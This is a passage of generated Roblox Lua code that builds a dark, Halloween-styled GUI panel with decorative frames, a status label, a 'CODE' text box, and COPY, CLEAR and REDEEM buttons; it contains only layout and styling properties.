G.Frame_335.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_335.BackgroundTransparency = 1
G.Frame_335.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_335.Size = UDim2.new(0, 11, 0, 5)
G.Frame_335.Parent = G.Frame_326

-- Frame_336 (Frame)
G.Frame_336 = Instance.new("Frame")
G.Frame_336.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_336.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_336.BorderSizePixel = 0
G.Frame_336.Position = UDim2.new(0.5, 1, 0.5, 0)
G.Frame_336.Size = UDim2.new(0, 3, 0, 2)
G.Frame_336.Parent = G.Frame_335

-- UICorner_222 (UICorner)
G.UICorner_222 = Instance.new("UICorner")
G.UICorner_222.CornerRadius = UDim.new(0, 9999)
G.UICorner_222.Parent = G.Frame_336

-- Frame_337 (Frame)
G.Frame_337 = Instance.new("Frame")
G.Frame_337.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_337.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_337.BorderSizePixel = 0
G.Frame_337.Position = UDim2.new(0.5, 3, 0.5, 0)
G.Frame_337.Size = UDim2.new(0, 2, 0, 2)
G.Frame_337.Parent = G.Frame_335

-- UICorner_223 (UICorner)
G.UICorner_223 = Instance.new("UICorner")
G.UICorner_223.CornerRadius = UDim.new(0, 9999)
G.UICorner_223.Parent = G.Frame_337

-- Frame_338 (Frame)
G.Frame_338 = Instance.new("Frame")
G.Frame_338.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_338.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_338.BorderSizePixel = 0
G.Frame_338.Position = UDim2.new(0.5, 5, 0.5, -1)
G.Frame_338.Size = UDim2.new(0, 2, 0, 1)
G.Frame_338.Parent = G.Frame_335

-- UICorner_224 (UICorner)
G.UICorner_224 = Instance.new("UICorner")
G.UICorner_224.CornerRadius = UDim.new(0, 9999)
G.UICorner_224.Parent = G.Frame_338

-- Frame_339 (Frame)
G.Frame_339 = Instance.new("Frame")
G.Frame_339.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_339.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_339.BorderSizePixel = 0
G.Frame_339.Position = UDim2.new(0, 8, 0, 1)
G.Frame_339.Rotation = -14.036243438720703
G.Frame_339.Size = UDim2.new(0, 6, 0, 0)
G.Frame_339.Parent = G.Frame_335

-- Frame_340 (Frame)
G.Frame_340 = Instance.new("Frame")
G.Frame_340.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_340.BackgroundTransparency = 1
G.Frame_340.Size = UDim2.new(0, 15, 0, 7)
G.Frame_340.Visible = false
G.Frame_340.ZIndex = 6
G.Frame_340.Parent = G.HalloweenFx

-- Frame_341 (Frame)
G.Frame_341 = Instance.new("Frame")
G.Frame_341.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_341.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_341.BorderSizePixel = 0
G.Frame_341.Position = UDim2.new(0.5, 0, 0.55000001192092896, 0)
G.Frame_341.Size = UDim2.new(0, 3, 0, 4)
G.Frame_341.ZIndex = 2
G.Frame_341.Parent = G.Frame_340

-- UICorner_225 (UICorner)
G.UICorner_225 = Instance.new("UICorner")
G.UICorner_225.CornerRadius = UDim.new(0, 9999)
G.UICorner_225.Parent = G.Frame_341

-- Frame_342 (Frame)
G.Frame_342 = Instance.new("Frame")
G.Frame_342.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_342.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_342.BorderSizePixel = 0
G.Frame_342.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_342.Rotation = -18
G.Frame_342.Size = UDim2.new(0, 1, 0, 1)
G.Frame_342.ZIndex = 2
G.Frame_342.Parent = G.Frame_340

-- Frame_343 (Frame)
G.Frame_343 = Instance.new("Frame")
G.Frame_343.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_343.BackgroundTransparency = 1
G.Frame_343.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_343.Size = UDim2.new(0, 14, 0, 6)
G.Frame_343.Parent = G.Frame_340

-- Frame_344 (Frame)
G.Frame_344 = Instance.new("Frame")
G.Frame_344.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_344.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_344.BorderSizePixel = 0
G.Frame_344.Position = UDim2.new(0.5, -1, 0.5, 0)
G.Frame_344.Size = UDim2.new(0, 4, 0, 3)
G.Frame_344.Parent = G.Frame_343

-- UICorner_226 (UICorner)
G.UICorner_226 = Instance.new("UICorner")
G.UICorner_226.CornerRadius = UDim.new(0, 9999)
G.UICorner_226.Parent = G.Frame_344

-- Frame_345 (Frame)
G.Frame_345 = Instance.new("Frame")
G.Frame_345.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_345.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_345.BorderSizePixel = 0
G.Frame_345.Position = UDim2.new(0.5, -4, 0.5, 0)
G.Frame_345.Size = UDim2.new(0, 3, 0, 3)
G.Frame_345.Parent = G.Frame_343

-- UICorner_227 (UICorner)
G.UICorner_227 = Instance.new("UICorner")
G.UICorner_227.CornerRadius = UDim.new(0, 9999)
G.UICorner_227.Parent = G.Frame_345

-- Frame_346 (Frame)
G.Frame_346 = Instance.new("Frame")
G.Frame_346.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_346.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_346.BorderSizePixel = 0
G.Frame_346.Position = UDim2.new(0.5, -6, 0.5, -1)
G.Frame_346.Size = UDim2.new(0, 3, 0, 2)
G.Frame_346.Parent = G.Frame_343

-- UICorner_228 (UICorner)
G.UICorner_228 = Instance.new("UICorner")
G.UICorner_228.CornerRadius = UDim.new(0, 9999)
G.UICorner_228.Parent = G.Frame_346

-- Frame_347 (Frame)
G.Frame_347 = Instance.new("Frame")
G.Frame_347.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_347.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_347.BorderSizePixel = 0
G.Frame_347.Position = UDim2.new(0, 3, 0, 1)
G.Frame_347.Rotation = -165.96376037597656
G.Frame_347.Size = UDim2.new(0, 7, 0, 0)
G.Frame_347.Parent = G.Frame_343

-- Frame_348 (Frame)
G.Frame_348 = Instance.new("Frame")
G.Frame_348.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_348.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_348.BorderSizePixel = 0
G.Frame_348.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_348.Rotation = 18
G.Frame_348.Size = UDim2.new(0, 1, 0, 1)
G.Frame_348.ZIndex = 2
G.Frame_348.Parent = G.Frame_340

-- Frame_349 (Frame)
G.Frame_349 = Instance.new("Frame")
G.Frame_349.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_349.BackgroundTransparency = 1
G.Frame_349.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_349.Size = UDim2.new(0, 14, 0, 6)
G.Frame_349.Parent = G.Frame_340

-- Frame_350 (Frame)
G.Frame_350 = Instance.new("Frame")
G.Frame_350.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_350.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_350.BorderSizePixel = 0
G.Frame_350.Position = UDim2.new(0.5, 1, 0.5, 0)
G.Frame_350.Size = UDim2.new(0, 4, 0, 3)
G.Frame_350.Parent = G.Frame_349

-- UICorner_229 (UICorner)
G.UICorner_229 = Instance.new("UICorner")
G.UICorner_229.CornerRadius = UDim.new(0, 9999)
G.UICorner_229.Parent = G.Frame_350

-- Frame_351 (Frame)
G.Frame_351 = Instance.new("Frame")
G.Frame_351.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_351.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_351.BorderSizePixel = 0
G.Frame_351.Position = UDim2.new(0.5, 4, 0.5, 0)
G.Frame_351.Size = UDim2.new(0, 3, 0, 3)
G.Frame_351.Parent = G.Frame_349

-- UICorner_230 (UICorner)
G.UICorner_230 = Instance.new("UICorner")
G.UICorner_230.CornerRadius = UDim.new(0, 9999)
G.UICorner_230.Parent = G.Frame_351

-- Frame_352 (Frame)
G.Frame_352 = Instance.new("Frame")
G.Frame_352.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_352.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_352.BorderSizePixel = 0
G.Frame_352.Position = UDim2.new(0.5, 6, 0.5, -1)
G.Frame_352.Size = UDim2.new(0, 3, 0, 2)
G.Frame_352.Parent = G.Frame_349

-- UICorner_231 (UICorner)
G.UICorner_231 = Instance.new("UICorner")
G.UICorner_231.CornerRadius = UDim.new(0, 9999)
G.UICorner_231.Parent = G.Frame_352

-- Frame_353 (Frame)
G.Frame_353 = Instance.new("Frame")
G.Frame_353.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_353.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_353.BorderSizePixel = 0
G.Frame_353.Position = UDim2.new(0, 10, 0, 1)
G.Frame_353.Rotation = -14.036243438720703
G.Frame_353.Size = UDim2.new(0, 7, 0, 0)
G.Frame_353.Parent = G.Frame_349

-- Frame_354 (Frame)
G.Frame_354 = Instance.new("Frame")
G.Frame_354.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_354.BackgroundTransparency = 1
G.Frame_354.Size = UDim2.new(0, 17, 0, 8)
G.Frame_354.Visible = false
G.Frame_354.ZIndex = 6
G.Frame_354.Parent = G.HalloweenFx

-- Frame_355 (Frame)
G.Frame_355 = Instance.new("Frame")
G.Frame_355.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_355.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_355.BorderSizePixel = 0
G.Frame_355.Position = UDim2.new(0.5, 0, 0.55000001192092896, 0)
G.Frame_355.Size = UDim2.new(0, 3, 0, 5)
G.Frame_355.ZIndex = 2
G.Frame_355.Parent = G.Frame_354

-- UICorner_232 (UICorner)
G.UICorner_232 = Instance.new("UICorner")
G.UICorner_232.CornerRadius = UDim.new(0, 9999)
G.UICorner_232.Parent = G.Frame_355

-- Frame_356 (Frame)
G.Frame_356 = Instance.new("Frame")
G.Frame_356.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_356.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_356.BorderSizePixel = 0
G.Frame_356.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_356.Rotation = -18
G.Frame_356.Size = UDim2.new(0, 1, 0, 2)
G.Frame_356.ZIndex = 2
G.Frame_356.Parent = G.Frame_354

-- Frame_357 (Frame)
G.Frame_357 = Instance.new("Frame")
G.Frame_357.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_357.BackgroundTransparency = 1
G.Frame_357.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_357.Size = UDim2.new(0, 16, 0, 6)
G.Frame_357.Parent = G.Frame_354

-- Frame_358 (Frame)
G.Frame_358 = Instance.new("Frame")
G.Frame_358.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_358.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_358.BorderSizePixel = 0
G.Frame_358.Position = UDim2.new(0.5, -2, 0.5, 0)
G.Frame_358.Size = UDim2.new(0, 4, 0, 4)
G.Frame_358.Parent = G.Frame_357

-- UICorner_233 (UICorner)
G.UICorner_233 = Instance.new("UICorner")
G.UICorner_233.CornerRadius = UDim.new(0, 9999)
G.UICorner_233.Parent = G.Frame_358

-- Frame_359 (Frame)
G.Frame_359 = Instance.new("Frame")
G.Frame_359.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_359.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_359.BorderSizePixel = 0
G.Frame_359.Position = UDim2.new(0.5, -4, 0.5, 0)
G.Frame_359.Size = UDim2.new(0, 4, 0, 3)
G.Frame_359.Parent = G.Frame_357

-- UICorner_234 (UICorner)
G.UICorner_234 = Instance.new("UICorner")
G.UICorner_234.CornerRadius = UDim.new(0, 9999)
G.UICorner_234.Parent = G.Frame_359

-- Frame_360 (Frame)
G.Frame_360 = Instance.new("Frame")
G.Frame_360.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_360.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_360.BorderSizePixel = 0
G.Frame_360.Position = UDim2.new(0.5, -6, 0.5, -1)
G.Frame_360.Size = UDim2.new(0, 3, 0, 2)
G.Frame_360.Parent = G.Frame_357

-- UICorner_235 (UICorner)
G.UICorner_235 = Instance.new("UICorner")
G.UICorner_235.CornerRadius = UDim.new(0, 9999)
G.UICorner_235.Parent = G.Frame_360

-- Frame_361 (Frame)
G.Frame_361 = Instance.new("Frame")
G.Frame_361.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_361.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_361.BorderSizePixel = 0
G.Frame_361.Position = UDim2.new(0, 4, 0, 1)
G.Frame_361.Rotation = -165.96376037597656
G.Frame_361.Size = UDim2.new(0, 8, 0, 0)
G.Frame_361.Parent = G.Frame_357

-- Frame_362 (Frame)
G.Frame_362 = Instance.new("Frame")
G.Frame_362.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_362.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_362.BorderSizePixel = 0
G.Frame_362.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_362.Rotation = 18
G.Frame_362.Size = UDim2.new(0, 1, 0, 2)
G.Frame_362.ZIndex = 2
G.Frame_362.Parent = G.Frame_354

-- Frame_363 (Frame)
G.Frame_363 = Instance.new("Frame")
G.Frame_363.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_363.BackgroundTransparency = 1
G.Frame_363.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_363.Size = UDim2.new(0, 16, 0, 6)
G.Frame_363.Parent = G.Frame_354

-- Frame_364 (Frame)
G.Frame_364 = Instance.new("Frame")
G.Frame_364.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_364.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_364.BorderSizePixel = 0
G.Frame_364.Position = UDim2.new(0.5, 2, 0.5, 0)
G.Frame_364.Size = UDim2.new(0, 4, 0, 4)
G.Frame_364.Parent = G.Frame_363

-- UICorner_236 (UICorner)
G.UICorner_236 = Instance.new("UICorner")
G.UICorner_236.CornerRadius = UDim.new(0, 9999)
G.UICorner_236.Parent = G.Frame_364

-- Frame_365 (Frame)
G.Frame_365 = Instance.new("Frame")
G.Frame_365.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_365.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_365.BorderSizePixel = 0
G.Frame_365.Position = UDim2.new(0.5, 4, 0.5, 0)
G.Frame_365.Size = UDim2.new(0, 4, 0, 3)
G.Frame_365.Parent = G.Frame_363

-- UICorner_237 (UICorner)
G.UICorner_237 = Instance.new("UICorner")
G.UICorner_237.CornerRadius = UDim.new(0, 9999)
G.UICorner_237.Parent = G.Frame_365

-- Frame_366 (Frame)
G.Frame_366 = Instance.new("Frame")
G.Frame_366.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_366.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_366.BorderSizePixel = 0
G.Frame_366.Position = UDim2.new(0.5, 6, 0.5, -1)
G.Frame_366.Size = UDim2.new(0, 3, 0, 2)
G.Frame_366.Parent = G.Frame_363

-- UICorner_238 (UICorner)
G.UICorner_238 = Instance.new("UICorner")
G.UICorner_238.CornerRadius = UDim.new(0, 9999)
G.UICorner_238.Parent = G.Frame_366

-- Frame_367 (Frame)
G.Frame_367 = Instance.new("Frame")
G.Frame_367.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_367.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_367.BorderSizePixel = 0
G.Frame_367.Position = UDim2.new(0, 12, 0, 1)
G.Frame_367.Rotation = -14.036243438720703
G.Frame_367.Size = UDim2.new(0, 8, 0, 0)
G.Frame_367.Parent = G.Frame_363

-- Frame_368 (Frame)
G.Frame_368 = Instance.new("Frame")
G.Frame_368.BackgroundTransparency = 1
G.Frame_368.Position = UDim2.new(0, 10, 0, 48)
G.Frame_368.Size = UDim2.new(1, -20, 1, -54)
G.Frame_368.Parent = G.Main

-- UIListLayout (UIListLayout)
G.UIListLayout = Instance.new("UIListLayout")
G.UIListLayout.Padding = UDim.new(0, 5)
G.UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
G.UIListLayout.Parent = G.Frame_368

-- Frame_369 (Frame)
G.Frame_369 = Instance.new("Frame")
G.Frame_369.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_369.BackgroundTransparency = 0.10000000149011612
G.Frame_369.BorderSizePixel = 0
G.Frame_369.LayoutOrder = 1
G.Frame_369.Size = UDim2.new(1, 0, 0, 32)
G.Frame_369.Parent = G.Frame_368

-- UICorner_239 (UICorner)
G.UICorner_239 = Instance.new("UICorner")
G.UICorner_239.CornerRadius = UDim.new(0, 9)
G.UICorner_239.Parent = G.Frame_369

-- UIStroke_9 (UIStroke)
G.UIStroke_9 = Instance.new("UIStroke")
G.UIStroke_9.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_9.Transparency = 0.30000001192092896
G.UIStroke_9.Parent = G.Frame_369

-- Frame_370 (Frame)
G.Frame_370 = Instance.new("Frame")
G.Frame_370.BackgroundColor3 = Color3.fromRGB(234, 226, 214)
G.Frame_370.BorderSizePixel = 0
G.Frame_370.Position = UDim2.new(0, 12, 0.5, -4)
G.Frame_370.Size = UDim2.new(0, 8, 0, 8)
G.Frame_370.Parent = G.Frame_369

-- UICorner_240 (UICorner)
G.UICorner_240 = Instance.new("UICorner")
G.UICorner_240.CornerRadius = UDim.new(0, 4)
G.UICorner_240.Parent = G.Frame_370

-- TextLabel_2 (TextLabel)
G.TextLabel_2 = Instance.new("TextLabel")
G.TextLabel_2.BackgroundTransparency = 1
G.TextLabel_2.Position = UDim2.new(0, 28, 0, 0)
G.TextLabel_2.Size = UDim2.new(1, -32, 1, 0)
G.TextLabel_2.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_2.Text = "ready - press F to listen"
G.TextLabel_2.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextLabel_2.TextSize = 12
G.TextLabel_2.TextTruncate = Enum.TextTruncate.AtEnd
G.TextLabel_2.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_2.Parent = G.Frame_369

-- Frame_371 (Frame)
G.Frame_371 = Instance.new("Frame")
G.Frame_371.BackgroundColor3 = Color3.fromRGB(150, 138, 152)
G.Frame_371.BackgroundTransparency = 1
G.Frame_371.BorderSizePixel = 0
G.Frame_371.Position = UDim2.new(0, 12, 0.5, -4)
G.Frame_371.Size = UDim2.new(0, 8, 0, 8)
G.Frame_371.Parent = G.Frame_369

-- UICorner_241 (UICorner)
G.UICorner_241 = Instance.new("UICorner")
G.UICorner_241.Parent = G.Frame_371

-- Frame_372 (Frame)
G.Frame_372 = Instance.new("Frame")
G.Frame_372.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_372.BackgroundTransparency = 0.10000000149011612
G.Frame_372.BorderSizePixel = 0
G.Frame_372.LayoutOrder = 2
G.Frame_372.Size = UDim2.new(1, 0, 0, 50)
G.Frame_372.Parent = G.Frame_368

-- UICorner_242 (UICorner)
G.UICorner_242 = Instance.new("UICorner")
G.UICorner_242.CornerRadius = UDim.new(0, 9)
G.UICorner_242.Parent = G.Frame_372

-- UIStroke_10 (UIStroke)
G.UIStroke_10 = Instance.new("UIStroke")
G.UIStroke_10.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_10.Transparency = 0.30000001192092896
G.UIStroke_10.Parent = G.Frame_372

-- TextLabel_3 (TextLabel)
G.TextLabel_3 = Instance.new("TextLabel")
G.TextLabel_3.BackgroundTransparency = 1
G.TextLabel_3.Position = UDim2.new(0, 11, 0, 5)
G.TextLabel_3.Size = UDim2.new(1, -16, 0, 11)
G.TextLabel_3.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Heavy, Enum.FontStyle.Normal)
G.TextLabel_3.Text = "CODE"
G.TextLabel_3.TextColor3 = Color3.fromRGB(214, 104, 36)
G.TextLabel_3.TextSize = 9
G.TextLabel_3.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_3.Parent = G.Frame_372

-- TextBox (TextBox)
G.TextBox = Instance.new("TextBox")
G.TextBox.BackgroundColor3 = Color3.fromRGB(11, 8, 14)
G.TextBox.BorderSizePixel = 0
G.TextBox.Position = UDim2.new(0, 9, 0, 18)
G.TextBox.Size = UDim2.new(1, -18, 0, 27)
G.TextBox.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Heavy, Enum.FontStyle.Normal)
G.TextBox.Text = ""
G.TextBox.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextBox.TextSize = 14
G.TextBox.TextXAlignment = Enum.TextXAlignment.Left
G.TextBox.ClearTextOnFocus = false
G.TextBox.PlaceholderColor3 = Color3.fromRGB(150, 138, 152)
G.TextBox.PlaceholderText = "type or snipe a code..."
G.TextBox.Parent = G.Frame_372

-- UICorner_243 (UICorner)
G.UICorner_243 = Instance.new("UICorner")
G.UICorner_243.CornerRadius = UDim.new(0, 7)
G.UICorner_243.Parent = G.TextBox

-- UIStroke_11 (UIStroke)
G.UIStroke_11 = Instance.new("UIStroke")
G.UIStroke_11.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_11.Thickness = 1.2000000476837158
G.UIStroke_11.Transparency = 0.25
G.UIStroke_11.Parent = G.TextBox

-- UIPadding (UIPadding)
G.UIPadding = Instance.new("UIPadding")
G.UIPadding.PaddingLeft = UDim.new(0, 9)
G.UIPadding.PaddingRight = UDim.new(0, 9)
G.UIPadding.Parent = G.TextBox

-- UIScale_14 (UIScale)
G.UIScale_14 = Instance.new("UIScale")
G.UIScale_14.Parent = G.Frame_372

-- Frame_373 (Frame)
G.Frame_373 = Instance.new("Frame")
G.Frame_373.BackgroundTransparency = 1
G.Frame_373.LayoutOrder = 3
G.Frame_373.Size = UDim2.new(1, 0, 0, 33)
G.Frame_373.Parent = G.Frame_368

-- UIListLayout_2 (UIListLayout)
G.UIListLayout_2 = Instance.new("UIListLayout")
G.UIListLayout_2.FillDirection = Enum.FillDirection.Horizontal
G.UIListLayout_2.Padding = UDim.new(0, 6)
G.UIListLayout_2.SortOrder = Enum.SortOrder.LayoutOrder
G.UIListLayout_2.Parent = G.Frame_373

-- TextButton_6 (TextButton)
G.TextButton_6 = Instance.new("TextButton")
G.TextButton_6.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_6.BorderSizePixel = 0
G.TextButton_6.LayoutOrder = 1
G.TextButton_6.Size = UDim2.new(0.3333333432674408, -4, 1, 0)
G.TextButton_6.AutoButtonColor = false
G.TextButton_6.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_6.Text = "COPY"
G.TextButton_6.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_6.TextSize = 12
G.TextButton_6.Parent = G.Frame_373

-- UICorner_244 (UICorner)
G.UICorner_244 = Instance.new("UICorner")
G.UICorner_244.Parent = G.TextButton_6

-- UIStroke_12 (UIStroke)
G.UIStroke_12 = Instance.new("UIStroke")
G.UIStroke_12.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_12.Transparency = 0.20000000298023224
G.UIStroke_12.Parent = G.TextButton_6

-- UIScale_15 (UIScale)
G.UIScale_15 = Instance.new("UIScale")
G.UIScale_15.Parent = G.TextButton_6

-- Frame_374 (Frame)
G.Frame_374 = Instance.new("Frame")
G.Frame_374.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_374.BackgroundTransparency = 1
G.Frame_374.BorderSizePixel = 0
G.Frame_374.Size = UDim2.new(1, 0, 1, 0)
G.Frame_374.ZIndex = 4
G.Frame_374.Parent = G.TextButton_6

-- UICorner_245 (UICorner)
G.UICorner_245 = Instance.new("UICorner")
G.UICorner_245.Parent = G.Frame_374

-- TextButton_7 (TextButton)
G.TextButton_7 = Instance.new("TextButton")
G.TextButton_7.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_7.BorderSizePixel = 0
G.TextButton_7.LayoutOrder = 2
G.TextButton_7.Size = UDim2.new(0.3333333432674408, -4, 1, 0)
G.TextButton_7.AutoButtonColor = false
G.TextButton_7.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_7.Text = "CLEAR"
G.TextButton_7.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_7.TextSize = 12
G.TextButton_7.Parent = G.Frame_373

-- UICorner_246 (UICorner)
G.UICorner_246 = Instance.new("UICorner")
G.UICorner_246.Parent = G.TextButton_7

-- UIStroke_13 (UIStroke)
G.UIStroke_13 = Instance.new("UIStroke")
G.UIStroke_13.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_13.Transparency = 0.20000000298023224
G.UIStroke_13.Parent = G.TextButton_7

-- UIScale_16 (UIScale)
G.UIScale_16 = Instance.new("UIScale")
G.UIScale_16.Parent = G.TextButton_7

-- Frame_375 (Frame)
G.Frame_375 = Instance.new("Frame")
G.Frame_375.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_375.BackgroundTransparency = 1
G.Frame_375.BorderSizePixel = 0
G.Frame_375.Size = UDim2.new(1, 0, 1, 0)
G.Frame_375.ZIndex = 4
G.Frame_375.Parent = G.TextButton_7

-- UICorner_247 (UICorner)
G.UICorner_247 = Instance.new("UICorner")
G.UICorner_247.Parent = G.Frame_375

-- TextButton_8 (TextButton)
G.TextButton_8 = Instance.new("TextButton")
G.TextButton_8.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.TextButton_8.BorderSizePixel = 0
G.TextButton_8.LayoutOrder = 3
G.TextButton_8.Size = UDim2.new(0.3333333432674408, -4, 1, 0)
G.TextButton_8.AutoButtonColor = false
G.TextButton_8.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Heavy, Enum.FontStyle.Normal)
G.TextButton_8.Text = "REDEEM"
G.TextButton_8.TextColor3 = Color3.fromRGB(30, 12, 4)
G.TextButton_8.TextSize = 13
G.TextButton_8.Parent = G.Frame_373

-- UICorner_248 (UICorner)
G.UICorner_248 = Instance.new("UICorner")
G.UICorner_248.Parent = G.TextButton_8

-- UIGradient_5 (UIGradient)
G.UIGradient_5 = Instance.new("UIGradient")
G.UIGradient_5.Color = ColorSequence.new({ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)), ColorSequenceKeypoint.new(1, Color3.fromRGB(179, 157, 156))})
G.UIGradient_5.Rotation = 90
G.UIGradient_5.Parent = G.TextButton_8

-- UIScale_17 (UIScale)
G.UIScale_17 = Instance.new("UIScale")
G.UIScale_17.Parent = G.TextButton_8

-- Frame_376 (Frame)
G.Frame_376 = Instance.new("Frame")
G.Frame_376.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_376.BackgroundTransparency = 1
G.Frame_376.BorderSizePixel = 0
G.Frame_376.Size = UDim2.new(1, 0, 1, 0)
G.Frame_376.ZIndex = 4
G.Frame_376.Parent = G.TextButton_8

-- UICorner_249 (UICorner)
G.UICorner_249 = Instance.new("UICorner")
G.UICorner_249.Parent = G.Frame_376

-- Frame_377 (Frame)
G.Frame_377 = Instance.new("Frame")
G.Frame_377.BackgroundTransparency = 1
G.Frame_377.ClipsDescendants = true
G.Frame_377.Size = UDim2.new(1, 0, 1, 0)
G.Frame_377.ZIndex = 2
G.Frame_377.Parent = G.TextButton_8

-- UICorner_250 (UICorner)
G.UICorner_250 = Instance.new("UICorner")
G.UICorner_250.Parent = G.Frame_377

-- Frame_378 (Frame)
G.Frame_378 = Instance.new("Frame")
G.Frame_378.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_378.BackgroundTransparency = 0.69999998807907104
G.Frame_378.BorderSizePixel = 0
G.Frame_378.Position = UDim2.new(-0.40000000596046448, 0, 0, 0)
G.Frame_378.Rotation = 18
G.Frame_378.Size = UDim2.new(0, 34, 1, 0)
G.Frame_378.ZIndex = 2
G.Frame_378.Parent = G.Frame_377

-- UIGradient_6 (UIGradient)
G.UIGradient_6 = Instance.new("UIGradient")
G.UIGradient_6.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 1, 0), NumberSequenceKeypoint.new(0.5, 0, 0), NumberSequenceKeypoint.new(1, 1, 0)})
G.UIGradient_6.Parent = G.Frame_378

-- Frame_379 (Frame)
G.Frame_379 = Instance.new("Frame")
G.Frame_379.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_379.BackgroundTransparency = 0.10000000149011612
G.Frame_379.BorderSizePixel = 0
G.Frame_379.LayoutOrder = 4
G.Frame_379.Size = UDim2.new(1, 0, 0, 31)
G.Frame_379.Parent = G.Frame_368

